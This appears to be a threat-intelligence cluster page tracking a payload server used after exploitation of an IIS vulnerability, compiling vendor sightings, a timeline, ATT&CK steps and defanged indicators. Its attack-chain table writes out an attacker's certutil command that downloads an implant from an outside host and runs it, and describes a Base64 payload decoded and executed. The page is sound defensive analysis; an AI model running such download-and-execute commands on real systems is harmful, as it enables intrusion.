# C-16: `FinalNimAgent.exe` payload server (132.243.175[.]158:8008)

**Cluster confidence:** medium · **CVE:** CVE-2026-142748 · **Last updated:** 2026-12-14

## Bottom line

We assess that the downloads of `FinalNimAgent.exe` from 132.243.175[.]158:8008, saved as `iis2.exe`, that Sophos and Acronis saw are probably (likely, 55–80%) one delivery operation run from one payload server. Sophos saw `certutil` and `curl` download `finalnimagent.exe` from the server, save it as `iis2.exe` and usually run it at once, and download a Base64 file from the same server that was decoded to `conhost.exe` and run; each command wrote to `%TEMP%\o` and `%TEMP%\e` and appended `nemesiis-end`. Acronis calls the file "a Nim implant" among its long tail of smaller operators, without mentioning a wrapper. Huntress's IOC CSV lists the same URL with a SHA-256.

The medium grade covers Sophos's and Acronis's sightings and Huntress's listing, tied by one strong overlap: the same download URL on the same server, with the same saved name, `iis2.exe`, which comes from the same download command, so it is not counted as a second overlap. This activity was part of [C-07](C-07-nemesiis-end-toolset.md) until C-07 was retired on 2026-12-14; Sophos saw the downloads inside the `NEMESIIS-END` wrapper, which Acronis calls a public exploit marker. One operator is not shown.

- **Evidence base:** at least 1 independent observation: Sophos's customer telemetry ("some hosts"; first reported 2026-12-09). Acronis's endpoint telemetry (no date or host count) may share hosts with Sophos's, so it is not counted separately. Huntress's IOC listing (vantage not stated) may be a further sighting and is not counted. Field Effect's IOC rows credited to Sophos relay Sophos's sighting and are not counted again.
- **Defined by:** shared infrastructure
- **Main alternative:** the server hosts a tool that several operators download; Sophos notes that IP addresses can be reallocated. Unit 42 also reports "an implant named FinalNimAgent, downloaded with certutil" without a host or hash (Possibly related).

## Vendor names

_How each source names this activity._

| Source | Name or label used | Link |
| --- | --- | --- |
| Sophos | No name: the payload commands from 132.243.175[.]158 on port 8008 | [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys) |
| Acronis | "a Nim implant (FinalNimAgent.exe, saved as iis2.exe)" under "The long tail"; IOC table "Nim implant" | [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/) |
| Huntress | `FinalNimAgent.exe` from 132.243.175[.]158:8008 (IOC table and CSV, no description) | [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) |
| Field Effect | No name: relays the `iis2.exe` download (Update 3), crediting Sophos in its IOC table | [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) |

## Timeline (UTC)

_Dated events in time order._

| Time (UTC) | Event | Source | Observation |
| --- | --- | --- | --- |
| by 2026-12-09T21:55Z | Sophos reports `certutil` and `curl` downloads of `finalnimagent.exe` from 132.243.175[.]158:8008, saved as `iis2.exe`, and of a Base64 file decoded to `conhost.exe`, each writing to `o` and `e` and appending `nemesiis-end` (activity times not given; the archived copy of 21:55Z shows the section) | Sophos | ✔ observed (customer telemetry) |
| 2026-12-09T23:40Z | Field Effect Update 3 relays the `iis2.exe` download without naming the vendor; its IOC table credits Sophos | Field Effect | ↪ relayed (Sophos) |
| 2026-12-10 | Huntress's IOC CSV lists `FinalNimAgent.exe` from 132.243.175[.]158:8008 with its SHA-256; Sophos's IOC CSV lists the same URL with a SHA-1 and the `filebase64` URL | Huntress, Sophos | publication (vantage not stated; Sophos: "From Sophos telemetry") |
| 2026-12-10T22:10Z | Acronis publishes its `FinalNimAgent.exe` sighting (activity time not given) | Acronis | publication (endpoint telemetry) |

## Attack chain

_One row per step; legend: ✔ observed · ~ inferred · ↪ relayed · blank = not reported_

| Step | ATT&CK | Sophos | Acronis | Huntress |
| --- | --- | --- | --- | --- |
| NemesIIS exploitation of the IIS worker | T1190 Exploit Public-Facing Application | ~ (reported as NemesIIS post-exploitation) | ✔ | |
| Command in the `NEMESIIS-END` output wrapper (`%TEMP%\o`, `%TEMP%\e`) | T1059.003 Windows Command Shell; T1074.001 Local Data Staging | ✔ | | |
| `start /b cmd /c "certutil.exe -urlcache -f <url>/finalnimagent.exe iis2.exe && start iis2.exe"` (Figure 3, image-read); also `certutil` or `curl` saving it without running it | T1105 Ingress Tool Transfer; T1204.002 Malicious File | ✔ | ✔ (`FinalNimAgent.exe` saved as `iis2.exe`) | ✔ (URL and hash listed) |
| `certutil` download of a Base64 file, decoded to `conhost.exe`, run, encoded file deleted | T1140 Deobfuscate/Decode Files; T1036.005 Match Legitimate Name; T1070.004 File Deletion | ✔ | | |

## Infrastructure

_Defanged indicators only._

| Indicator (defanged) | Role | Hosting | First–last seen | Sources |
| --- | --- | --- | --- | --- |
| 132.243.175[.]158, 132.243.175[.]158:8008 | payload_host | not stated (Sophos: IP addresses can be reallocated) | not reported (first reported 2026-12-09) | Sophos; Huntress; Acronis (port 8008); Field Effect (relaying Sophos) |
| hxxp://132.243.175[.]158:8008/FinalNimAgent.exe, hxxp://132.243.175[.]158:8008/filebase64 | download_url | same host | not reported (first reported 2026-12-10 as URLs) | Sophos, Huntress and Acronis (`FinalNimAgent.exe` only) |

## Indicators and detections

- [indicators.md](../indicators.md): C-16 medium: 132.243.175[.]158 and port 8008, the `FinalNimAgent.exe` and `filebase64` URLs, the `FinalNimAgent.exe` hashes (Huntress SHA-256 `7ae476e5…`, Sophos SHA-1 `ffa12db7…`), `finalnimagent.exe` and `iis2.exe`. Generic and untagged: `conhost.exe`, `%TEMP%\o` and `%TEMP%\e`; the `NEMESIIS-END` and `nemesiis-end` markers are untagged (public exploit markers, Acronis).
- [detections.md](../detections.md): [D-02](../detections.md#d-02-iis-worker-starts-compiler-pairs-exploit-checks-and-discovery-commands) (`certutil` downloads under `w3wp.exe`); [D-24](../detections.md#d-24-sophos-product-coverage-named-by-sophos) (Sophos names `Troj/NimAgnt-A` among its payload detections; that it covers `FinalNimAgent.exe` is our reading).

## Discrepancies and variants

_Where sources disagree or differ._

| Topic | Source | Says | CONFLICT or VARIANT |
| --- | --- | --- | --- |
| Marker spelling | Sophos | Table 1 spells it `NEMESIIS-END`, while its text and Figure 3 (image-read) show the payload commands appending `nemesiis-end` | VARIANT |
| `FinalNimAgent.exe` hashes | Huntress, Sophos | Huntress gives a SHA-256, Sophos a SHA-1 for the same URL; the types differ, so the files cannot be compared | Neither (not comparable) |
| Wrapper | Sophos, Acronis | Sophos saw the downloads in the `NEMESIIS-END` wrapper; Acronis does not mention a wrapper | Neither (Acronis is silent) |

## Possibly related

_Low-confidence links that do not make the activity a member._

| Activity | Evidence | Confidence | Sources |
| --- | --- | --- | --- |
| Unit 42's "implant named FinalNimAgent, downloaded with certutil" (one of its post-exploitation tool sets) | Same implant name and download tool; Unit 42 publishes no URL, host or hash, so the file cannot be compared | low | [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) |

Links made only through the `NEMESIIS-END` output wrapper are not recorded: Acronis calls it a public exploit marker, shared by every user of the exploit, so it is not an articulable overlap with one specific cluster.

## Open questions and intelligence gaps

- **What `FinalNimAgent.exe` and the `conhost.exe` payload do:** Sophos and Huntress list hashes but describe neither; Acronis calls it a Nim implant only.
- **Scale and dates:** "some hosts" (Sophos) is the only count; no source gives activity times.

## Sources

- [Sophos: NemesIIS (CVE-2026-142748) exploitation targets ASP.NET machine keys](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys), initial release (2026-12-09: Table 1, Figure 3 and the payload paragraph), and its [IOC CSV](https://github.com/sophoslabs/IoCs/blob/90fa8b34351881764ed3fe5c3557f3a609efd8da/NemesIIS_IOCs_Dec2026.csv) (commit of 2026-12-10)
- [Acronis TRU: NemesIIS, 48 hours in: Who is exploiting CVE-2026-142748 and what do they want?](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/) (2026-12-10): The long tail; Indicators of compromise
- [Huntress IOC CSV](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) for the `FinalNimAgent.exe` URL and hash
- [Field Effect: Mass exploitation of NemesIIS (CVE-2026-142748) against IIS servers](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748), Update 3 and IOC table (relayed)
- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (possibly related only)
